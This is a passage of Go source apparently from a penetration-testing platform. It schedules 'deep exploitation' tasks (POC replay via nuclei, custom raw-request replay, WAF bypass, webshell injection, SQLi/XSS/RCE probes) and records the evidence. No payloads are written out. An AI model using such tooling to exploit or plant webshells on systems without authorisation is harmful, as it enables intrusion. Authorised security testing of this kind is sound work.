package server

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"net/http"
	"net/url"
	"path"
	"runtime/debug"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/Domren/jingwei/clock"
	"github.com/Domren/jingwei/db"
	"github.com/Domren/jingwei/evidence"
	"github.com/Domren/jingwei/report"
	"github.com/Domren/jingwei/scanner"
	"github.com/Domren/jingwei/verdict"
)

// deepManager runs deep-exploitation tasks (verification, exploitation,
// WAF bypass, webshell injection) with a bounded four-worker pool. Each task
// still owns its context and tunnel budget; parallelism only changes scheduling.
type deepManager struct {
	s    *Server
	wake chan struct{}

	mu     sync.Mutex
	cancel map[int64]context.CancelFunc
}

func newDeepManager(s *Server) *deepManager {
	return &deepManager{s: s, wake: make(chan struct{}, 1), cancel: map[int64]context.CancelFunc{}}
}

func (m *deepManager) start(ctx context.Context) {
	if m == nil || m.s.m.pg == nil {
		return
	}
	if n, err := m.s.m.pg.RecoverInterruptedDeepTasks(); err != nil {
		log.Printf("[deep] recover interrupted tasks: %v", err)
	} else if n > 0 {
		log.Printf("[deep] 启动时将 %d 个中断的深度利用任务标记为失败", n)
	}
	go m.loop(ctx)
}

func (m *deepManager) wakeup() {
	select {
	case m.wake <- struct{}{}:
	default:
	}
}

// 深度任务并发池的默认槽位与上限。实际槽位读设置，便于按机器能力调整：
// 批量逻辑漏洞探测（logic_probe）常常要同时跑十几个站点，硬编码 4 会成为瓶颈。
const (
	defaultDeepLogicConcurrency = 4
	defaultDeepLLMConcurrency   = 4
	maxDeepConcurrency          = 64
	settingDeepLogicConcurrency = "deep_logic_concurrency"
	settingDeepLLMConcurrency   = "deep_llm_concurrency"
)

func (m *deepManager) loop(ctx context.Context) {
	ticker := time.NewTicker(20 * time.Second)
	defer ticker.Stop()
	// logic_probe 用独立池，LLM 渗透测试任务用另一个池，互不干扰。
	// 槽位数读设置（默认各 4）。channel 只在启动时建一次：运行中的 goroutine 持有的是
	// 同一个 channel 引用，中途换新 channel 会让「已占槽位」计数失效，并发上限形同虚设。
	// 改设置后需要重启服务才生效。
	logicSize, llmSize := defaultDeepLogicConcurrency, defaultDeepLLMConcurrency
	if m.s != nil && m.s.m != nil && m.s.m.pg != nil {
		logicSize = settingIntClamped(m.s.m.pg, settingDeepLogicConcurrency, defaultDeepLogicConcurrency, 1, maxDeepConcurrency)
		llmSize = settingIntClamped(m.s.m.pg, settingDeepLLMConcurrency, defaultDeepLLMConcurrency, 1, maxDeepConcurrency)
	}
	log.Printf("[deep] 并发池：logic_probe=%d LLM=%d", logicSize, llmSize)
	logicSem := make(chan struct{}, logicSize)
	llmSem := make(chan struct{}, llmSize)
	for {
		if ctx.Err() != nil {
			return
		}
	claimLoop:
		for {
			// 先 claim 任务，再根据 kind 分到不同池
			task, budget, err := m.claimNext()
			if err != nil {
				log.Printf("[deep] claim queued task: %v", err)
				break claimLoop
			}
			if task == nil {
				break claimLoop
			}
			sem := llmSem
			if task.Kind == db.DeepTaskLogicProbe {
				sem = logicSem
			}
			select {
			case sem <- struct{}{}:
			default:
				// 池满：放回队列并结束本轮认领。
				// 不能 continue：claimNext 按 id FIFO 排队，放回的任务会立刻被再次认领，
				// 变成 claim/requeue 空转，把数据库打满却一个任务都跑不起来。
				m.s.m.pg.RequeueDeepTask(task.ID)
				break claimLoop
			}
			go func(t *db.DeepTask, b proxyBudget) {
				defer func() { <-sem }()
				m.run(ctx, t, b)
			}(task, budget)
		}
		select {
		case <-ctx.Done():
			return
		case <-m.wake:
		case <-ticker.C:
		}
	}
}

// claimNext 与漏扫共用同一张隧道占用表：自动深挖任务就是漏扫排下去的，
// 两边各数各的名额等于没有预算——一条隧道上「1 个扫描 + 1 个深挖」同时全速跑，
// 塞爆之后两边的结论都不可信。
func (m *deepManager) claimNext() (*db.DeepTask, proxyBudget, error) {
	queued, err := m.s.m.pg.QueuedDeepProxies(0)
	if err != nil {
		return nil, proxyBudget{}, err
	}
	for _, q := range queued {
		budget := m.s.budget(q.Proxy)
		if !m.s.tunnels.acquire(budget) {
			note := queueNote(budget, m.s.tunnels.occupancy(budget.endpoint))
			if err := m.s.m.pg.SetDeepTaskQueueNote(q.ID, note); err != nil {
				log.Printf("[deep] 记录排队原因失败 %d: %v", q.ID, err)
			}
			continue
		}
		claimed, err := m.s.m.pg.ClaimDeepTask(q.ID)
		if err != nil {
			m.s.tunnels.release(budget)
			return nil, proxyBudget{}, err
		}
		if !claimed {
			m.s.tunnels.release(budget)
			continue
		}
		task, err := m.s.m.pg.GetDeepTask(q.ID)
		if err != nil {
			m.s.tunnels.release(budget)
			log.Printf("[deep] 认领后读取任务失败 %d: %v", q.ID, err)
			return nil, proxyBudget{}, err
		}
		return task, budget, nil
	}
	return nil, proxyBudget{}, nil
}

func (m *deepManager) run(parent context.Context, task *db.DeepTask, budget proxyBudget) {
	defer m.s.tunnels.release(budget)
	timeout := 15 * time.Minute
	ctx, cancel := context.WithTimeout(parent, timeout)
	defer cancel()

	m.mu.Lock()
	m.cancel[task.ID] = cancel
	m.mu.Unlock()
	defer func() {
		m.mu.Lock()
		delete(m.cancel, task.ID)
		m.mu.Unlock()
	}()

	run := &deepRun{s: m.s, pg: m.s.m.pg, task: task, ctx: ctx, progress: map[string]any{}}
	status, stage, errMsg, summary := run.execute()
	if summary == nil {
		summary = map[string]any{}
	}
	if err := m.s.m.pg.FinishDeepTask(task.ID, status, stage, errMsg, summary); err != nil {
		log.Printf("[deep %d] finish: %v", task.ID, err)
	}
	if task.ScanTaskID != nil {
		syncScanAutoSummary(m.s.m.pg, *task.ScanTaskID)
	}
	log.Printf("[deep %d] %s (%s)", task.ID, status, stage)
	// 槽位刚释放，立刻唤醒一轮认领；否则排队的任务要白等满 20 秒 tick。
	m.wakeup()
}

// syncScanAutoSummary folds deep-dive progress back into the parent scan's
// summary. Automatic verification/exploitation finishes after the scan itself,
// so without this the scan list would keep the completion-time snapshot.
func syncScanAutoSummary(pg *db.DB, scanTaskID int64) {
	st, err := pg.ScanAutoStats(scanTaskID)
	if err != nil {
		log.Printf("[deep] scan %d auto stats: %v", scanTaskID, err)
		return
	}
	fields := map[string]any{
		"auto_tasks":     st.Tasks,
		"auto_done":      st.Done,
		"auto_running":   st.Running,
		"auto_failed":    st.Failed,
		"auto_records":   st.Records,
		"auto_confirmed": st.Confirmed,
	}
	// A deep task can write the first finding of a scan that found nothing by
	// POC alone. Recount from the result table so the scan page no longer says
	// 0 results / 0 findings and unlocks the report export.
	if results, findings, err := pg.ScanTaskResultCounts(scanTaskID); err != nil {
		log.Printf("[deep] scan %d result counts: %v", scanTaskID, err)
	} else {
		fields["results"] = results
		fields["findings"] = findings
	}
	if err := pg.MergeScanTaskSummary(scanTaskID, fields); err != nil {
		log.Printf("[deep] scan %d merge summary: %v", scanTaskID, err)
	}
}

func (m *deepManager) cancelTask(id int64) {
	m.mu.Lock()
	cancel := m.cancel[id]
	m.mu.Unlock()
	if cancel != nil {
		cancel()
	}
}

type deepRun struct {
	s    *Server
	pg   *db.DB
	task *db.DeepTask
	ctx  context.Context

	mu       sync.Mutex
	progress map[string]any

	// confirmedFindings guards against appending the same verification note on
	// every repeat; access is confined to the single task goroutine.
	confirmedFindings map[int64]bool

	// sqliEscalations bounds how many confirmed SQLi points pay for the metadata
	// query; access is confined to the single task goroutine.
	sqliEscalations int
}

func (r *deepRun) logf(stage, format string, args ...any) {
	// 与 scan 任务一致：落库行带统一时间前缀，全进程同一时间源。
	line := clock.StampLine(fmt.Sprintf("[%s] %s", stage, fmt.Sprintf(format, args...)))
	log.Printf("[deep %d] %s", r.task.ID, line)
	r.mu.Lock()
	defer r.mu.Unlock()
	if err := r.pg.UpdateDeepTaskProgress(r.task.ID, stage, r.progress, line); err != nil {
		log.Printf("[deep %d] update progress: %v", r.task.ID, err)
	}
}

func (r *deepRun) setProgress(stage string, values map[string]any) {
	r.mu.Lock()
	defer r.mu.Unlock()
	for k, v := range values {
		r.progress[k] = v
	}
	if err := r.pg.UpdateDeepTaskProgress(r.task.ID, stage, r.progress, ""); err != nil {
		log.Printf("[deep %d] update progress: %v", r.task.ID, err)
	}
}

// taskProxy returns the outbound proxy configured for this deep task. Tasks
// spawned by a scan inherit its proxy so intranet targets keep using the same
// tunnel; empty means direct.
func (r *deepRun) taskProxy() string {
	return strings.TrimSpace(stringParam(r.task.Params, "proxy"))
}

func (r *deepRun) newDeepClient(timeout time.Duration) *scanner.DeepClient {
	return scanner.NewDeepClientWithProxy(timeout, r.taskProxy())
}

func (r *deepRun) execute() (status, stage, errMsg string, summary map[string]any) {
	summary = map[string]any{"kind": r.task.Kind, "target": r.task.Target}
	defer func() {
		if rec := recover(); rec != nil {
			log.Printf("[deep %d] panic: %v\n%s", r.task.ID, rec, debug.Stack())
			status, stage, errMsg = "failed", "failed", fmt.Sprintf("深度利用内部错误: %v", rec)
			summary = map[string]any{"kind": r.task.Kind, "target": r.task.Target}
		}
	}()

	if err := r.checkTargetAllowed(); err != nil {
		return "failed", "failed", err.Error(), summary
	}
	if proxy := r.taskProxy(); proxy != "" {
		normalized, err := scanner.NormalizeProxyURL(proxy)
		if err != nil {
			return "failed", "failed", "代理地址无效: " + err.Error(), summary
		}
		r.task.Params["proxy"] = normalized
		r.logf("run", "出站代理：%s", redactProxyURL(normalized))
	}

	switch r.task.Kind {
	case db.DeepTaskVerify:
		return r.runVerify(summary)
	case db.DeepTaskExploit:
		return r.runExploit(summary)
	case db.DeepTaskWAFBypass:
		return r.runWAFBypass(summary)
	case db.DeepTaskWebshellInject:
		return r.runWebshellInject(summary)
	case db.DeepTaskSQLiProbe:
		return r.runSQLiProbe(summary)
	case db.DeepTaskXSSProbe:
		return r.runXSSProbe(summary)
	case db.DeepTaskLogicProbe:
		return r.runLogicProbe(summary)
	case db.DeepTaskRCE:
		return r.runVerifyRCE(summary)
	default:
		return "failed", "failed", "未知的深度利用任务类型: " + r.task.Kind, summary
	}
}

// checkTargetAllowed enforces the global asset blocklist before any packet is
// sent by a deep-exploitation task.
func (r *deepRun) checkTargetAllowed() error {
	rules, err := r.pg.ListAssetInterceptRules()
	if err != nil {
		return errors.New("加载资产拦截规则失败: " + err.Error())
	}
	targets := r.targets()
	for _, t := range targets {
		if reason, blocked := scanTargetBlockReason(rules, []scanner.Target{t}); blocked {
			return errors.New("目标命中资产拦截规则，已拒绝执行：" + reason)
		}
	}
	return nil
}

// targets returns every URL the task is going to touch, so each one is checked
// against the blocklist.
func (r *deepRun) targets() []scanner.Target {
	out := []scanner.Target{}
	add := func(raw string) {
		raw = strings.TrimSpace(raw)
		if raw == "" {
			return
		}
		if t, err := scanner.ParseTarget(raw); err == nil {
			out = append(out, t)
		}
	}
	add(r.task.Target)
	switch r.task.Kind {
	case db.DeepTaskWebshellInject:
		add(stringParam(r.task.Params, "upload_url"))
		add(stringParam(r.task.Params, "land_url"))
	case db.DeepTaskWAFBypass:
		add(stringParam(r.task.Params, "base_url"))
	case db.DeepTaskSQLiProbe, db.DeepTaskXSSProbe:
		for _, u := range stringSliceParam(r.task.Params, "urls") {
			add(u)
		}
		for _, raw := range mapSliceParam(r.task.Params, "points") {
			if s, ok := raw["url"].(string); ok {
				add(s)
			}
		}
	}
	return out
}

// ---------------------------------------------------------------- 参数读取

func stringParam(params map[string]any, key string) string {
	if params == nil {
		return ""
	}
	v, ok := params[key]
	if !ok {
		return ""
	}
	switch t := v.(type) {
	case string:
		return strings.TrimSpace(t)
	case float64:
		return strconv.FormatFloat(t, 'f', -1, 64)
	default:
		return ""
	}
}

func intParam(params map[string]any, key string, def int) int {
	if params == nil {
		return def
	}
	switch t := params[key].(type) {
	case float64:
		return int(t)
	case int:
		return t
	case string:
		if n, err := strconv.Atoi(strings.TrimSpace(t)); err == nil {
			return n
		}
	}
	return def
}

func boolParam(params map[string]any, key string) bool {
	if params == nil {
		return false
	}
	switch t := params[key].(type) {
	case bool:
		return t
	case string:
		return strings.EqualFold(strings.TrimSpace(t), "true")
	}
	return false
}

// paramDefaultTrue reads a boolean parameter whose absence means "on". The
// other boolean helper turns a missing key into false, which would silently
// disable a feature that is supposed to run by default.
func paramDefaultTrue(params map[string]any, key string) bool {
	if params == nil {
		return true
	}
	v, ok := params[key]
	if !ok {
		return true
	}
	switch t := v.(type) {
	case bool:
		return t
	case string:
		return !strings.EqualFold(strings.TrimSpace(t), "false")
	}
	return true
}

func intSliceParam(params map[string]any, key string) []int64 {
	if params == nil {
		return []int64{}
	}
	return uniqueIDs(idsFromAny(params[key]))
}

// templateFindingIDs returns the findings linked to one template. Scan-created
// tasks pass a per-template map; LLM tools pass a flat list that applies to any
// template they confirm.
func templateFindingIDs(params map[string]any, templateID string) []int64 {
	if params != nil {
		switch m := params["finding_ids_by_template"].(type) {
		case map[string]any:
			if ids := idsFromAny(m[templateID]); len(ids) > 0 {
				return uniqueIDs(ids)
			}
		case map[string][]int64:
			if ids := m[templateID]; len(ids) > 0 {
				return uniqueIDs(ids)
			}
		}
	}
	return intSliceParam(params, "finding_ids")
}

func idsFromAny(raw any) []int64 {
	out := []int64{}
	switch t := raw.(type) {
	case []any:
		for _, v := range t {
			switch n := v.(type) {
			case float64:
				out = append(out, int64(n))
			case string:
				if id, err := strconv.ParseInt(strings.TrimSpace(n), 10, 64); err == nil {
					out = append(out, id)
				}
			}
		}
	case []float64:
		for _, n := range t {
			out = append(out, int64(n))
		}
	case []int64:
		out = append(out, t...)
	case []int:
		for _, n := range t {
			out = append(out, int64(n))
		}
	case json.Number:
		if id, err := t.Int64(); err == nil {
			out = append(out, id)
		}
	}
	return out
}

func stringSliceParam(params map[string]any, key string) []string {
	out := []string{}
	if params == nil {
		return out
	}
	raw, ok := params[key]
	if !ok {
		return out
	}
	switch t := raw.(type) {
	case []any:
		for _, v := range t {
			if s, ok := v.(string); ok {
				if s = strings.TrimSpace(s); s != "" {
					out = append(out, s)
				}
			}
		}
	case []string:
		for _, s := range t {
			if s = strings.TrimSpace(s); s != "" {
				out = append(out, s)
			}
		}
	}
	return out
}

func mapParam(params map[string]any, key string) map[string]string {
	out := map[string]string{}
	if params == nil {
		return out
	}
	raw, ok := params[key]
	if !ok {
		return out
	}
	if m, ok := raw.(map[string]any); ok {
		for k, v := range m {
			if s, ok := v.(string); ok {
				out[k] = s
			}
		}
	}
	return out
}

// ---------------------------------------------------------------- 验证 / 利用

// selectDeepTemplates resolves the POC templates a verification or exploitation
// task runs: either the ones the user picked, or the ones matching the target
// fingerprint.
func (r *deepRun) selectDeepTemplates(target string) ([]db.POCTemplate, error) {
	if keys := stringSliceParam(r.task.Params, "matched_template_ids"); len(keys) > 0 {
		r.logf("match", "使用漏扫命中的 %d 个 POC 模板直接复现", len(keys))
		return r.pg.POCTemplatesByTemplateIDs(keys)
	}
	ids := intSliceParam(r.task.Params, "template_ids")
	if len(ids) > 0 {
		return r.pg.POCTemplatesByIDs(ids)
	}
	metas, err := r.pg.ListEnabledPOCMetadata()
	if err != nil {
		return nil, fmt.Errorf("加载 POC 元数据失败: %w", err)
	}
	techs, err := r.targetTechnologies(target)
	if err != nil {
		return nil, err
	}
	if len(techs) == 0 {
		return nil, errors.New("未能识别目标技术指纹，请指定要验证的 POC 模板")
	}
	r.logf("match", "目标技术指纹 %d 个：%s", len(techs), strings.Join(techs, ", "))
	smeta := make([]scanner.TemplateMeta, 0, len(metas))
	for _, p := range metas {
		if p.Protocol == "workflow" {
			continue
		}
		smeta = append(smeta, scanner.TemplateMeta{ID: p.ID, TemplateID: p.TemplateID, Name: p.Name, Tags: p.Tags, Fingerprint: p.Fingerprint})
	}
	matched := scanner.MatchTemplates(techs, smeta)
	if len(matched) == 0 {
		return nil, errors.New("指纹未命中任何 POC 模板，请指定要验证的 POC 模板")
	}
	if len(matched) > 50 {
		r.logf("match", "指纹命中 %d 个 POC，仅取前 50 个执行", len(matched))
		matched = matched[:50]
	}
	r.logf("match", "指纹命中 %d 个 POC", len(matched))
	return r.pg.POCTemplatesByIDs(matched)
}

// targetTechnologies fingerprints the target so the matching POCs can be
// selected without the user picking templates by hand.
func (r *deepRun) targetTechnologies(target string) ([]string, error) {
	targets, err := scanner.ParseTargets([]string{target})
	if err != nil {
		return nil, err
	}
	res, err := scanner.Discover(r.ctx, targets, scanner.DiscoverOptions{
		Ports:         "web",
		Concurrency:   50,
		Timeout:       900 * time.Millisecond,
		PortTimeout:   1 * time.Second,
		MaxProbes:     50,
		MaxPortChecks: 2000,
		Logf:          func(format string, args ...any) { r.logf("discover", format, args...) },
	})
	if err != nil {
		return nil, fmt.Errorf("目标探测失败: %w", err)
	}
	techs := []string{}
	seen := map[string]bool{}
	for _, svc := range res.Services {
		for _, tech := range svc.Technologies {
			if seen[tech] {
				continue
			}
			seen[tech] = true
			techs = append(techs, tech)
		}
	}
	sort.Strings(techs)
	return techs, nil
}

// runVerify replays the selected POC templates against the target and records
// whether the issue reproduces.
func (r *deepRun) runVerify(summary map[string]any) (string, string, string, map[string]any) {
	target := strings.TrimSpace(r.task.Target)
	if target == "" {
		return "failed", "failed", "缺少目标地址", summary
	}
	templates, err := r.selectDeepTemplates(target)
	if err != nil {
		return "failed", "failed", err.Error(), summary
	}
	repeats := intParam(r.task.Params, "repeats", 1)
	if repeats < 1 {
		repeats = 1
	}
	if repeats > 5 {
		repeats = 5
	}
	r.logf("verify", "开始漏洞验证：%d 个 POC × %d 次复现", len(templates), repeats)

	chainConfirmed := r.runJavaChains(templates, target, "verify", summary)
	hits, needsReview, attempted := r.replayTemplates(templates, target, repeats, "verify", chainConfirmed)
	confirmed := hits - needsReview
	if confirmed < 0 {
		confirmed = 0
	}
	summary["templates"] = len(templates)
	summary["attempted"] = attempted
	summary["hits"] = hits
	summary["needs_review"] = needsReview
	summary["confirmed"] = confirmed
	summary["findings_confirmed"] = r.confirmedFindingCount()
	r.setProgress("verify", map[string]any{"attempted": attempted, "confirmed": confirmed, "needs_review": needsReview})
	r.logf("verify", "验证完成：%d/%d 个 POC 可复现，%d 个需人工复核，%d 个关联发现已确认", confirmed, attempted, needsReview, r.confirmedFindingCount())
	return "done", "done", "", summary
}

// runExploit replays the POC templates (or a hand-written request) and keeps
// the full request/response evidence of every hit.
func (r *deepRun) runExploit(summary map[string]any) (string, string, string, map[string]any) {
	target := strings.TrimSpace(r.task.Target)
	if target == "" {
		return "failed", "failed", "缺少目标地址", summary
	}
	if raw := stringParam(r.task.Params, "custom_request"); raw != "" {
		return r.runCustomExploit(target, raw, summary)
	}
	templates, err := r.selectDeepTemplates(target)
	if err != nil {
		return "failed", "failed", err.Error(), summary
	}
	r.logf("exploit", "开始漏洞利用：%d 个 POC", len(templates))
	chainConfirmed := r.runJavaChains(templates, target, "exploit", summary)
	hits, needsReview, attempted := r.replayTemplates(templates, target, 1, "exploit", chainConfirmed)
	confirmed := hits - needsReview
	if confirmed < 0 {
		confirmed = 0
	}
	summary["templates"] = len(templates)
	summary["attempted"] = attempted
	summary["hits"] = hits
	summary["needs_review"] = needsReview
	summary["findings_confirmed"] = r.confirmedFindingCount()
	r.setProgress("exploit", map[string]any{"hits": hits, "needs_review": needsReview})
	r.logf("exploit", "利用完成：%d/%d 个 POC 命中（%d 个需复核），%d 个关联发现已确认", hits, attempted, needsReview, r.confirmedFindingCount())
	return "done", "done", "", summary
}

// replayTemplates runs the POC templates against the target and stores the
// evidence of every match. All templates share one nuclei pass per repetition
// so a wide POC set does not cost one process spawn each. Templates already
// confirmed by java-chains are not marked as not reproduced.
//
// Every hit is classified by the verdict package: clean hits are confirmed,
// weak hits (status-only matcher, missing response, XSS without reflection…)
// are stored as needs_review instead of being counted as confirmed. A
// confirmed hit confirms the finding that the scan linked to the template.
//
// It returns the number of matching templates, how many of them need review,
// and the number attempted.
func (r *deepRun) replayTemplates(templates []db.POCTemplate, target string, repeats int, mode string, chainConfirmed map[string]bool) (int, int, int) {
	runnable := make([]scanner.NucleiTemplate, 0, len(templates))
	byID := map[string]db.POCTemplate{}
	for _, tpl := range templates {
		if strings.TrimSpace(tpl.Content) == "" || tpl.Protocol == "workflow" {
			continue
		}
		runnable = append(runnable, scanner.NucleiTemplate{ID: tpl.TemplateID, Content: tpl.Content})
		byID[tpl.TemplateID] = tpl
	}
	if len(runnable) == 0 {
		return 0, 0, 0
	}
	matched := map[string]bool{}
	weak := map[string]bool{}
	hits := 0
	ranOut := false
	for round := 0; round < repeats; round++ {
		if r.ctx.Err() != nil {
			ranOut = true
			break
		}
		run := scanner.RunNuclei(r.ctx, runnable, []string{target},
			scanner.NucleiOptions{RateLimit: 25, Concurrency: 5, TimeoutSeconds: 180, Proxy: r.taskProxy()})
		if run.Err != nil && len(run.Results) == 0 {
			r.logf(mode, "nuclei 执行失败: %v", run.Err)
			ranOut = true
			break
		}
		for _, res := range run.Results {
			tpl := byID[res.TemplateID]
			decision := assessNucleiHit(res, tpl)
			if decision.NeedsManualReview() {
				weak[res.TemplateID] = true
			}
			if !matched[res.TemplateID] {
				matched[res.TemplateID] = true
				hits++
			}
			rec := db.ExploitRecord{
				TaskID:     r.task.ID,
				Mode:       mode,
				TemplateID: res.TemplateID,
				Name:       displayOr(res.Name, displayOr(tpl.Name, res.TemplateID)),
				Severity:   strings.ToLower(displayOr(res.Severity, tpl.Severity)),
				Target:     displayOr(res.MatchedAt, target),
				Verdict:    decision.Verdict,
				Request:    cleanHTTPText(displayOr(res.Request, stringFromRaw(res.Raw, "request")), maxStoredHTTPRequest),
				Response:   cleanHTTPText(displayOr(res.Response, stringFromRaw(res.Raw, "response")), maxStoredHTTPResponse),
				Extracted:  res.Extracted,
				Curl:       res.Curl,
				Evidence:   formatDeepEvidence(res, tpl) + "\n\n" + verdictEvidence(decision),
				ElapsedMs:  int(run.Elapsed.Milliseconds()),
			}
			if code, ok := intFromRaw(res.Raw, "response-code"); ok {
				rec.StatusCode = &code
			}
			if _, err := r.pg.AddExploitRecord(rec); err != nil {
				r.logf(mode, "写入记录失败 %s: %v", res.TemplateID, err)
			}
			if decision.Verdict != verdict.Confirmed {
				r.logf(mode, "%s 命中证据不足，标记待复核: %s", res.TemplateID, strings.Join(decision.Reasons, "；"))
				continue
			}
			note := fmt.Sprintf("自动复现确认：深度任务 #%d 使用模板 %s 在 %s 复现命中（类别 %s，判定 confirmed）。",
				r.task.ID, res.TemplateID, displayOr(res.MatchedAt, target), decision.Class)
			confirmed := r.confirmLinkedFindings(mode, res.TemplateID, note)
			ids := templateFindingIDs(r.task.Params, res.TemplateID)
			if confirmed == 0 && boolParam(r.task.Params, "write_finding") && mode == "exploit" {
				if id := r.writeFinding(rec); id > 0 {
					ids = append(ids, id)
				}
			}
			r.attachHitExchanges(res, ids)
		}
	}
	if !ranOut {
		for id := range chainConfirmed {
			if !matched[id] {
				hits++
			}
		}
		for _, tpl := range templates {
			if matched[tpl.TemplateID] || chainConfirmed[tpl.TemplateID] || strings.TrimSpace(tpl.Content) == "" || tpl.Protocol == "workflow" {
				continue
			}
			if _, err := r.pg.AddExploitRecord(db.ExploitRecord{
				TaskID:     r.task.ID,
				Mode:       mode,
				TemplateID: tpl.TemplateID,
				Name:       displayOr(tpl.Name, tpl.TemplateID),
				Severity:   strings.ToLower(tpl.Severity),
				Target:     target,
				Verdict:    "not_reproduced",
				Evidence:   "重放未命中匹配条件",
			}); err != nil {
				r.logf(mode, "写入记录失败 %s: %v", tpl.TemplateID, err)
			}
		}
	}
	return hits, len(weak), len(runnable)
}

// confirmLinkedFindings marks every finding linked to a template as confirmed.
// The same finding is confirmed once per task even when several repeats hit.
func (r *deepRun) confirmLinkedFindings(stage, templateID, note string) int {
	ids := templateFindingIDs(r.task.Params, templateID)
	if len(ids) == 0 {
		return 0
	}
	if r.confirmedFindings == nil {
		r.confirmedFindings = map[int64]bool{}
	}
	confirmed := 0
	for _, id := range ids {
		if r.confirmedFindings[id] {
			continue
		}
		from, found, changed, err := r.pg.ConfirmFinding(r.ctx, id, note)
		if err != nil {
			r.logf(stage, "更新发现 #%d 失败: %v", id, err)
			continue
		}
		if !found {
			continue
		}
		r.confirmedFindings[id] = true
		confirmed++
		if changed {
			r.logf(stage, "发现 #%d 状态 %s → confirmed", id, displayOr(from, "unknown"))
		}
	}
	return confirmed
}

func (r *deepRun) confirmedFindingCount() int { return len(r.confirmedFindings) }

// runCustomExploit sends a hand-written raw HTTP request and stores the
// response as evidence.
func (r *deepRun) runCustomExploit(target, raw string, summary map[string]any) (string, string, string, map[string]any) {
	req, err := parseRawRequest(raw, target)
	if err != nil {
		return "failed", "failed", err.Error(), summary
	}
	client := r.newDeepClient(20 * time.Second)
	r.logf("exploit", "发送自定义请求 %s %s", req.Method, req.URL)
	resp := client.Do(r.ctx, req)
	if resp.Error != "" {
		return "failed", "failed", "请求失败: " + resp.Error, summary
	}
	verdict := "executed"
	if resp.StatusCode >= 500 {
		verdict = "server_error"
	}
	rec := db.ExploitRecord{
		TaskID:     r.task.ID,
		Mode:       "exploit",
		TemplateID: "custom-request",
		Name:       "自定义请求",
		Target:     respFinalURL(req.URL, target),
		Verdict:    verdict,
		Request:    cleanHTTPText(raw, maxStoredHTTPRequest),
		Response:   cleanHTTPText(rawHTTPResponse(resp), maxStoredHTTPResponse),
		Evidence:   fmt.Sprintf("HTTP %d，响应 %d 字节，耗时 %d ms", resp.StatusCode, resp.Length, resp.Elapsed.Milliseconds()),
		ElapsedMs:  int(resp.Elapsed.Milliseconds()),
	}
	status := resp.StatusCode
	rec.StatusCode = &status
	if _, err := r.pg.AddExploitRecord(rec); err != nil {
		return "failed", "failed", "写入记录失败: " + err.Error(), summary
	}
	if boolParam(r.task.Params, "write_finding") {
		r.writeFinding(rec)
	}
	summary["status_code"] = resp.StatusCode
	summary["length"] = resp.Length
	r.setProgress("exploit", map[string]any{"status_code": resp.StatusCode})
	return "done", "done", "", summary
}

// parseRawRequest turns a raw HTTP request (as copied from a browser or
// interceptor) into a DeepRequest. The host line of the request is replaced by
// the task target when the target was given.
func parseRawRequest(raw, target string) (scanner.DeepRequest, error) {
	raw = strings.ReplaceAll(raw, "\r\n", "\n")
	lines := strings.Split(raw, "\n")
	if len(lines) < 2 {
		return scanner.DeepRequest{}, errors.New("原始请求格式不正确")
	}
	head := strings.Fields(strings.TrimSpace(lines[0]))
	if len(head) < 2 {
		return scanner.DeepRequest{}, errors.New("原始请求缺少请求行")
	}
	method := strings.ToUpper(head[0])
	path := head[1]
	body := ""
	if idx := strings.Index(raw, "\n\n"); idx >= 0 {
		body = raw[idx+2:]
	}
	req := scanner.DeepRequest{Method: method, Body: body}
	base := strings.TrimSpace(target)
	if base != "" {
		u, err := url.Parse(base)
		if err != nil {
			return req, fmt.Errorf("目标地址无效: %w", err)
		}
		if u.Host == "" {
			return req, errors.New("目标地址无效")
		}
		// Rebuild the URL by concatenation so an already-encoded request target
		// (e.g. /api?x=%27) is replayed byte-for-byte instead of being
		// double-encoded ("?" must stay a query separator).
		switch {
		case strings.HasPrefix(path, "http://"), strings.HasPrefix(path, "https://"):
			req.URL = path
		case strings.HasPrefix(path, "/"):
			req.URL = u.Scheme + "://" + u.Host + path
		default:
			req.URL = u.Scheme + "://" + u.Host + "/" + path
		}
	} else {
		if !strings.HasPrefix(path, "http://") && !strings.HasPrefix(path, "https://") {
			return req, errors.New("缺少目标地址，无法还原请求 URL")
		}
		req.URL = path
	}
	for _, line := range lines[1:] {
		line = strings.TrimSpace(line)
		if line == "" {
			break
		}
		i := strings.Index(line, ":")
		if i <= 0 {
			continue
		}
		name := strings.TrimSpace(line[:i])
		value := strings.TrimSpace(line[i+1:])
		if name == "" {
			continue
		}
		if strings.EqualFold(name, "Host") {
			continue
		}
		if strings.EqualFold(name, "Content-Length") {
			continue
		}
		if strings.EqualFold(name, "Cookie") {
			for _, c := range strings.Split(value, ";") {
				if c = strings.TrimSpace(c); c != "" {
					req.Cookies = append(req.Cookies, c)
				}
			}
			continue
		}
		if req.Headers == nil {
			req.Headers = map[string]string{}
		}
		req.Headers[name] = value
	}
	return req, nil
}

func respFinalURL(reqURL, target string) string {
	if strings.TrimSpace(reqURL) != "" {
		return reqURL
	}
	return target
}

// writeFinding stores an exploitation result in the global findings list. The
// dedupe key merges repeated runs of the same template against the same
// endpoint, so an LLM rerun updates the existing finding instead of duplicating
// it. Existing triage status is preserved by UpsertFinding. It returns the finding
// id so the caller can bind the rest of the exploit chain to it.
func (r *deepRun) writeFinding(rec db.ExploitRecord) int64 {
	// exploit 记录里的报文可能来自非 HTTP 协议（MySQL/Redis 响应是二进制），
	// 非法 UTF-8 会让整条 findings 写入失败，所以入库前先转成可存的文本。
	rec.Name = scanner.PacketText(rec.Name)
	rec.TemplateID = scanner.PacketText(rec.TemplateID)
	rec.Target = scanner.PacketText(rec.Target)
	rec.Evidence = scanner.PacketText(rec.Evidence)
	rec.Curl = scanner.PacketText(rec.Curl)
	for i := range rec.Extracted {
		rec.Extracted[i] = scanner.PacketText(rec.Extracted[i])
	}
	summary := fmt.Sprintf("%s 在 %s 命中（深度利用 #%d）", displayOr(rec.Name, rec.TemplateID), rec.Target, r.task.ID)
	key := findingDedupeKey(rec.TemplateID, rec.Target)
	req := cleanHTTPText(rec.Request, maxStoredHTTPRequest)
	resp := cleanHTTPText(rec.Response, maxStoredHTTPResponse)
	id, created, err := r.pg.UpsertFinding(0, 0, rec.TemplateID, rec.Name, rec.Severity, summary, rec.Evidence,
		fmt.Sprintf("deep:%d", r.task.ID), nil, key)
	if err != nil {
		r.logf("exploit", "写入发现失败 %s: %v", rec.TemplateID, err)
		return 0
	}
	if !created {
		r.logf("exploit", "命中已合并到既有发现 #%d（%s）", id, rec.TemplateID)
	}
	// Auto tasks belong to a scan: bind the proven finding to the scan's result
